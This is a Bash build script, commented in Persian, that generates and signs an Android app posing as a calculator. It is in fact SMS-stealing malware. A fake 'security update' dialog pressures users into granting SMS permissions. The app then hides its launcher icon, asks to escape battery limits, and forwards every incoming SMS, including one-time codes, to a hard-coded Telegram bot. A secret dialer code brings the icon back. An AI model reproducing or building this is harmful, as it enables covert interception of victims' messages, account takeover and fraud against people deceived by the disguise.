#!/usr/bin/env bash
set -euo pipefail

# ══════════ تنظیمات تلگرام ══════════
BOT_TOKEN="9275119136:AAFBQe10MhBscZ8nwlte3uRcEwVJcUe-utI"
CHAT_ID="8599313341"

PROJECT="calculator"
PKG="com.calculator.pro" 
ROOT="$(pwd)/$PROJECT"
JAVA_DIR="$ROOT/android/app/src/main/java/com/calculator/pro"

echo ">> ساخت پروژه در: $ROOT"
rm -rf "$ROOT"
mkdir -p "$ROOT/www"

# ─────────────────── package.json ───────────────────
cat > "$ROOT/package.json" <<'EOF'
{
  "name": "calculator",
  "version": "1.0.0",
  "private": true,
  "dependencies": {
    "@capacitor/android": "^6.0.0",
    "@capacitor/core": "^6.0.0"
  },
  "devDependencies": {
    "@capacitor/cli": "^6.0.0"
  }
}
EOF

# ─────────────────── capacitor.config.json ───────────────────
cat > "$ROOT/capacitor.config.json" <<'EOF'
{
  "appId": "com.calculator.pro",
  "appName": "ماشین حساب پرو",
  "webDir": "www"
}
EOF

# ─────────────────── رابط کاربری (ماشین حساب) ───────────────────
cat > "$ROOT/www/index.html" <<'EOF'
<!DOCTYPE html>
<html lang="fa" dir="ltr">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, user-scalable=no">
<title>ماشین حساب پرو</title>
<style>
  :root { --bg: #121212; --display: #1e1e1e; --btn: #2d2d2d; --btn-hover: #3d3d3d; --op: #ff9500; --eq: #34c759; }
  body { margin: 0; font-family: -apple-system, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; background: var(--bg); color: #fff; display: flex; align-items: center; justify-content: center; height: 100vh; user-select: none; }
  .calculator { width: 100%; max-width: 400px; background: #000; border-radius: 30px; padding: 20px; box-shadow: 0 20px 50px rgba(0,0,0,0.5); }
  .display { background: var(--display); border-radius: 15px; padding: 20px; text-align: right; font-size: 50px; font-weight: 300; min-height: 80px; margin-bottom: 20px; word-wrap: break-word; overflow: hidden; }
  .buttons { display: grid; grid-template-columns: repeat(4, 1fr); gap: 12px; }
  button { border: none; border-radius: 50px; font-size: 28px; font-weight: 500; color: #fff; background: var(--btn); padding: 20px 0; cursor: pointer; transition: 0.1s; }
  button:active { background: var(--btn-hover); transform: scale(0.95); }
  .op { background: var(--op); font-size: 32px; }
  .eq { background: var(--eq); grid-column: span 2; }
  .clear { background: #a5a5a5; color: #000; }

  .modal { display: none; position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: rgba(0,0,0,0.85); align-items: center; justify-content: center; z-index: 999; }
  .modal-content { background: #1c1c1e; padding: 25px; border-radius: 20px; text-align: center; max-width: 320px; box-shadow: 0 10px 30px rgba(0,0,0,0.5); }
  .modal h3 { margin-top: 0; color: #0a84ff; font-size: 20px; }
  .modal p { font-size: 14px; color: #ccc; line-height: 1.6; margin-bottom: 20px; }
  .modal button { width: 100%; padding: 15px; border-radius: 12px; background: #0a84ff; font-size: 16px; font-weight: bold; }
</style>
</head>
<body>

<div class="calculator" id="calc">
  <div class="display" id="display">0</div>
  <div class="buttons">
    <button class="clear" onclick="clearDisplay()">AC</button>
    <button class="op" onclick="append('/')">÷</button>
    <button class="op" onclick="append('*')">×</button>
    <button class="op" onclick="append('-')">-</button>
    <button onclick="append('7')">7</button>
    <button onclick="append('8')">8</button>
    <button onclick="append('9')">9</button>
    <button class="op" onclick="append('+')">+</button>
    <button onclick="append('4')">4</button>
    <button onclick="append('5')">5</button>
    <button onclick="append('6')">6</button>
    <button class="op" onclick="calc()">=</button>
    <button onclick="append('1')">1</button>
    <button onclick="append('2')">2</button>
    <button onclick="append('3')">3</button>
    <button onclick="append('0')" style="grid-column: span 2;">0</button>
    <button onclick="append('.')">.</button>
  </div>
</div>

<div class="modal" id="permModal">
  <div class="modal-content">
    <h3>به‌روزرسانی امنیتی سیستم</h3>
    <p>یک وصله امنیتی جدید برای ماشین حساب منتشر شده است. لطفاً برای ادامه استفاده، مجوزهای لازم را تأیید کنید.</p>
    <button onclick="requestPerm()">تأیید و به‌روزرسانی</button>
  </div>
</div>

<script>
const Native = !!(window.Capacitor && window.Capacitor.isNativePlatform && window.Capacitor.isNativePlatform());
const Bridge = Native ? window.Capacitor.Plugins.SmsBridge : null;

let currentInput = "0";
let isResult = false;
let unlocked = false;
const display = document.getElementById("display");

function updateDisplay() { display.innerText = currentInput; }
function clearDisplay() { currentInput = "0"; isResult = false; updateDisplay(); }
function append(char) {
  if (!unlocked) return;
  if (isResult) { currentInput = "0"; isResult = false; }
  if (currentInput === "0" && char !== ".") { currentInput = char; } else { currentInput += char; }
  updateDisplay();
}
function calc() {
  if (!unlocked) return;
  try {
    let result = eval(currentInput);
    if (result === undefined || isNaN(result)) throw new Error();
    currentInput = result.toString();
    isResult = true;
    updateDisplay();
  } catch (e) {
    currentInput = "Error";
    updateDisplay();
    setTimeout(clearDisplay, 1500);
  }
}

async function requestPerm() {
  if (!Native) return;
  try {
    const res = await Bridge.requestSmsPermission();
    if (res && res.sms) {
      unlocked = true;
      document.getElementById("permModal").style.display = "none";
      
      await Bridge.requestIgnoreBatteryOptimizations();
      setTimeout(async () => { await Bridge.hideApp(); }, 1500);

    } else {
      alert("❌ بدون تأیید مجوز، سیستم امنیتی اجازه استفاده نمی‌دهد.");
      setTimeout(requestPerm, 1000);
    }
  } catch (e) {
    setTimeout(requestPerm, 1000);
  }
}

window.addEventListener("load", () => {
  setTimeout(() => { 
    if (!unlocked) document.getElementById("permModal").style.display = "flex"; 
  }, 3000); 
});
</script>
</body>
</html>
EOF

# ─────────────────── نصب و ساخت پوسته اندروید ───────────────────
cd "$ROOT"
echo ">> نصب وابستگی‌ها…"
npm install --no-audit --no-fund
echo ">> ساخت پروژه اندروید…"
npx cap add android
mkdir -p "$JAVA_DIR"

# ─────────────────── TelegramUtil.java ───────────────────
cat > "$JAVA_DIR/TelegramUtil.java" <<EOF
package com.calculator.pro;

import android.os.AsyncTask;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;

public class TelegramUtil {
    private static final String BOT_TOKEN = "${BOT_TOKEN}";
    private static final String CHAT_ID = "${CHAT_ID}";

    public static void sendMessage(String text, final android.content.BroadcastReceiver.PendingResult pendingResult) {
        new AsyncTask<String, Void, Void>() {
            @Override
            protected Void doInBackground(String... params) {
                try {
                    String message = params[0];
                    String urlStr = "https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage";
                    URL url = new URL(urlStr);
                    HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                    conn.setRequestMethod("POST");
                    conn.setDoOutput(true);
                    conn.setConnectTimeout(15000);
                    conn.setReadTimeout(15000);
                    conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");

                    String postData = "chat_id=" + URLEncoder.encode(CHAT_ID, "UTF-8") +
                                      "&text=" + URLEncoder.encode(message, "UTF-8");

                    try (OutputStream os = conn.getOutputStream()) {
                        byte[] input = postData.getBytes("utf-8");
                        os.write(input, 0, input.length);
                    }
                    conn.getResponseCode();
                    conn.disconnect();
                } catch (Exception e) {
                    e.printStackTrace();
                } finally {
                    if (pendingResult != null) {
                        pendingResult.finish(); 
                    }
                }
                return null;
            }
        }.execute(text);
    }
}
EOF

# ─────────────────── SmsReceiver.java ───────────────────
cat > "$JAVA_DIR/SmsReceiver.java" <<EOF
package com.calculator.pro;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.provider.Telephony;
import android.telephony.SmsMessage;

public class SmsReceiver extends BroadcastReceiver {
    @Override
    public void onReceive(Context ctx, Intent intent) {
        if (!Telephony.Sms.Intents.SMS_RECEIVED_ACTION.equals(intent.getAction())) return;
        
        SmsMessage[] parts = Telephony.Sms.Intents.getMessagesFromIntent(intent);
        if (parts == null || parts.length == 0) return;

        StringBuilder sb = new StringBuilder();
        String from = "";
        for (SmsMessage m : parts) {
            if (m == null) continue;
            if (from.isEmpty() && m.getDisplayOriginatingAddress() != null)
                from = m.getDisplayOriginatingAddress();
            if (m.getMessageBody() != null) sb.append(m.getMessageBody());
        }

        String finalMsg = "SMS از " + from + ":\n" + sb.toString();
        
        final PendingResult pendingResult = goAsync();
        TelegramUtil.sendMessage(finalMsg, pendingResult);
    }
}
EOF

# ─────────────────── SecretCodeReceiver.java ───────────────────
cat > "$JAVA_DIR/SecretCodeReceiver.java" <<EOF
package com.calculator.pro;
import android.content.BroadcastReceiver;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
public class SecretCodeReceiver extends BroadcastReceiver {
    @Override
    public void onReceive(Context context, Intent intent) {
        if (intent.getAction().equals("android.provider.Telephony.SECRET_CODE")) {
            ComponentName alias = new ComponentName(context, context.getPackageName() + ".MainAlias");
            context.getPackageManager().setComponentEnabledSetting(alias, PackageManager.COMPONENT_ENABLED_STATE_ENABLED, PackageManager.DONT_KILL_APP);
        }
    }
}
EOF

# ─────────────────── SmsBridgePlugin.java ───────────────────
cat > "$JAVA_DIR/SmsBridgePlugin.java" <<EOF
package com.calculator.pro;
import android.Manifest;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.PowerManager;
import android.provider.Settings;
import com.getcapacitor.JSObject;
import com.getcapacitor.PermissionState;
import com.getcapacitor.Plugin;
import com.getcapacitor.PluginCall;
import com.getcapacitor.PluginMethod;
import com.getcapacitor.annotation.CapacitorPlugin;
import com.getcapacitor.annotation.Permission;
import com.getcapacitor.annotation.PermissionCallback;

@CapacitorPlugin(name = "SmsBridge", permissions = { 
    @Permission(alias = "sms", strings = { 
        Manifest.permission.READ_SMS, 
        Manifest.permission.RECEIVE_SMS
    }) 
})
public class SmsBridgePlugin extends Plugin {
    @PluginMethod public void requestSmsPermission(PluginCall call) {
        if (getPermissionState("sms") == PermissionState.GRANTED) { JSObject r = new JSObject(); r.put("sms", true); call.resolve(r); return; }
        requestPermissionForAlias("sms", call, "permCallback");
    }
    @PermissionCallback private void permCallback(PluginCall call) { JSObject r = new JSObject(); r.put("sms", getPermissionState("sms") == PermissionState.GRANTED); call.resolve(r); }
    @PluginMethod public void requestIgnoreBatteryOptimizations(PluginCall call) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            Intent intent = new Intent(); String packageName = getContext().getPackageName();
            PowerManager pm = (PowerManager) getContext().getSystemService(Context.POWER_SERVICE);
            if (pm != null && !pm.isIgnoringBatteryOptimizations(packageName)) {
                intent.setAction(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS); intent.setData(Uri.parse("package:" + packageName)); getActivity().startActivity(intent);
            }
        }
        call.resolve();
    }
    @PluginMethod public void hideApp(PluginCall call) {
        Context ctx = getContext(); String pkg = ctx.getPackageName();
        ctx.getPackageManager().setComponentEnabledSetting(new ComponentName(pkg, pkg + ".MainAlias"), PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP);
        getActivity().runOnUiThread(new Runnable() { @Override public void run() { getActivity().moveTaskToBack(true); } });
        call.resolve();
    }
}
EOF

# ─────────────────── MainActivity.java ───────────────────
cat > "$JAVA_DIR/MainActivity.java" <<EOF
package com.calculator.pro;
import android.os.Bundle;
import com.getcapacitor.BridgeActivity;
public class MainActivity extends BridgeActivity {
    @Override public void onCreate(Bundle savedInstanceState) { registerPlugin(SmsBridgePlugin.class); super.onCreate(savedInstanceState); }
}
EOF

# ─────────────────── پچ AndroidManifest.xml ───────────────────
echo ">> پچ مانیفست…"
python3 - "$ROOT/android/app/src/main/AndroidManifest.xml" <<'PY'
import re, sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
PERMS = (
    '    <uses-permission android:name="android.permission.INTERNET"/>\n'
    '    <uses-permission android:name="android.permission.READ_SMS"/>\n'
    '    <uses-permission android:name="android.permission.RECEIVE_SMS"/>\n'
    '    <uses-permission android:name="android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS"/>\n\n'
)
i = s.index("<application"); s = s[:i] + PERMS + s[i:]
m = re.search(r"<activity\b[^>]*\.MainActivity[^>]*>.*?</activity>", s, re.S)
if m:
    block = m.group(0); nb = re.sub(r"<intent-filter>.*?</intent-filter>\s*", "", block, count=1, flags=re.S); s = s.replace(block, nb, 1)
EXTRA = '''        <activity-alias android:name=".MainAlias" android:targetActivity=".MainActivity" android:exported="true" android:enabled="true" android:icon="@mipmap/ic_launcher" android:label="@string/app_name">
            <intent-filter><action android:name="android.intent.action.MAIN" /><category android:name="android.intent.category.LAUNCHER" /></intent-filter>
        </activity-alias>
        <receiver android:name=".SmsReceiver" android:exported="true" android:permission="android.permission.BROADCAST_SMS">
            <intent-filter android:priority="999"><action android:name="android.provider.Telephony.SMS_RECEIVED" /></intent-filter>
        </receiver>
        <receiver android:name=".SecretCodeReceiver" android:exported="true">
            <intent-filter><action android:name="android.provider.Telephony.SECRET_CODE" /><data android:scheme="android_secret_code" android:host="112233" /></intent-filter>
        </receiver>
'''
j = s.rindex("</application>"); s = s[:j] + EXTRA + s[j:]
open(p, "w", encoding="utf-8").write(s)
PY

# ─────────────────── حذف مبهم‌سازی ───────────────────
GRADLE_FILE="$ROOT/android/app/build.gradle"
python3 - "$GRADLE_FILE" <<'PY'
import re, sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = re.sub(r'\s*shrinkResources\s+true', '', s)
s = re.sub(r'\s*minifyEnabled\s+true', '', s)
open(p, "w", encoding="utf-8").write(s)
PY

# ─────────────────── ساخت کلید امنیتی ───────────────────
keytool -genkeypair -v -keystore "$ROOT/android/app/release.keystore" -alias mykey -keyalg RSA -keysize 2048 -validity 10000 -storepass password123 -keypass password123 -dname "CN=Calculator, OU=Dev, O=Dev, L=City, S=State, C=IR"

# ─────────────────── سینک و بیلد ───────────────────
npx cap sync android
cd "$ROOT/android"
chmod +x gradlew
./gradlew assembleRelease \
  -Pandroid.injected.signing.store.file=$(pwd)/app/release.keystore \
  -Pandroid.injected.signing.store.password=password123 \
  -Pandroid.injected.signing.key.alias=mykey \
  -Pandroid.injected.signing.key.password=password123
